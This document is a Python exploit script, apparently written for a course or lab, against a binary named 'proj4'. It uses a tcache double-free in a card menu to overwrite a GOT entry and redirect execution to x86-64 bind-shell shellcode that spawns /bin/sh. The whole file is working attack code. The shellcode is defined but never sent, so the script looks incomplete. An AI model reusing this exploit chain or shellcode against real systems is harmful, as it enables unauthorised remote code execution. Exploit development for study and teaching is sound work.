#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwnlite import *
from pathlib import Path

#===========================================================
#       Set program specific variables here 
#===========================================================
EXE = "proj4"
TARGET_HOSTNAME = "172.16.11.100"
TARGET_PORT = 4444

#=======================================================================================
# This is all boilerplate for the template DO NOT EDIT UNLESS YOU KNOW WHAT YOU'RE DOING
#=======================================================================================

def start_local(argv=[], *a, **kw):
    '''Execute the target binary locally'''
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

def start_remote(argv=[], *a, **kw):
    '''Connect to the process on the remote host'''
    io : tube
    io = connect(host, port)
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)
    return io

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.LOCAL:
        return start_local(argv, *a, **kw)
    else:
        return start_remote(argv, *a, **kw)

def get_executable_path(name : str):
    return '/'.join(Path(name).resolve().parts)

# Set the actual values that will be used later
exe = get_executable_path(EXE)
host = args.HOST or TARGET_HOSTNAME
port = int(args.PORT or TARGET_PORT)



# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR
# ./exploit.py GDB HOST=example.com PORT=4141
if __name__ == "__main__":
#===========================================================
#        Edit gdbscript to add break points, etc. 
#===========================================================
    # Specify your GDB script here for debugging
    # GDB will be launched if the exploit is run via e.g.
    # ./exploit.py GDB
    gdbscript = '''
    tbreak main
    continue
    '''.format(**locals())


#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================

# instructions: just modify header information and run!

    # put shellcode in name...
    shellcode = bytes.fromhex("4831c04831ff4831f64831d24d31c06a025f6a015e6a065a6a29580f054989c04d31d241524152c604240266c744240288884889e641505f6a105a6a31580f0541505f6a015e6a32580f054889e64831c9b110514889e241505f6a2b580f05594d31c94989c14c89cf4831f66a035e48ffce6a21580f0575f64831ff57575e5a48bf2f2f62696e2f736848c1ef0857545f6a3b580f05")
    name = b'A'*200
    age = b'1'
    

    def intro(io):
        log.info(io.recvuntil(b'Please enter your name.\n'))
        io.sendline(name)
        log.info(io.recvuntil(b'Please enter your age\n'))
        io.sendline(age)
        log.info(io.recvuntil(b'5) Quit\n'))

    def addCard(io, cardName, cardType):
        io.sendline(b'1')
        log.info(io.recvuntil(b'What is the cards name? '))
        io.sendline(cardName)
        log.info(io.recvuntil(b'What is the type? '))
        io.sendline(cardType)
        log.info(io.recvuntil(b'5) Quit\n'))

    def removeCard(io, slot):
        io.sendline(b'3')
        log.info(io.recvuntil(b'Enter the slot number for the card to be removed. '))
        io.sendline(slot)
        log.info(io.recvuntil(b'5) Quit\n'))

    # intro
    io = start()
    intro(io)

    # allocate 9 cards
    for i in range(9):
        addCard(io, 'card' + str(i), 'AAAA');

    # fill tcache (7 frees)
    for i in range(1, 8):
        slot = str(i)
        removeCard(io, slot)

    # create loop
    removeCard(io, b'8')
    removeCard(io, b'9')
    removeCard(io, b'8')

    # allocate 7 cards
    for i in range(7):
        addCard(io, 'card' + str(i), 'AAAA');

    puts_addr = 0x602020
    shellcode_loc = 0x7fffffffdcf0
    addCard(io, puts_addr.to_bytes(8, 'little'), b'AAAAAAAAAAAAAAAA');
    addCard(io, b'AAAAAAAAAAAAAAAA', b'AAAAAAAAAAAAAAAA');
    addCard(io, b'AAAAAAAAAAAAAAAA', b'AAAAAAAAAAAAAAAA');
    addCard(io, shellcode_loc.to_bytes(8, 'little'), b'AAAAAAAAAAAAAAAA');

    #removeCard(io, b'9')
        
    io.interactive()

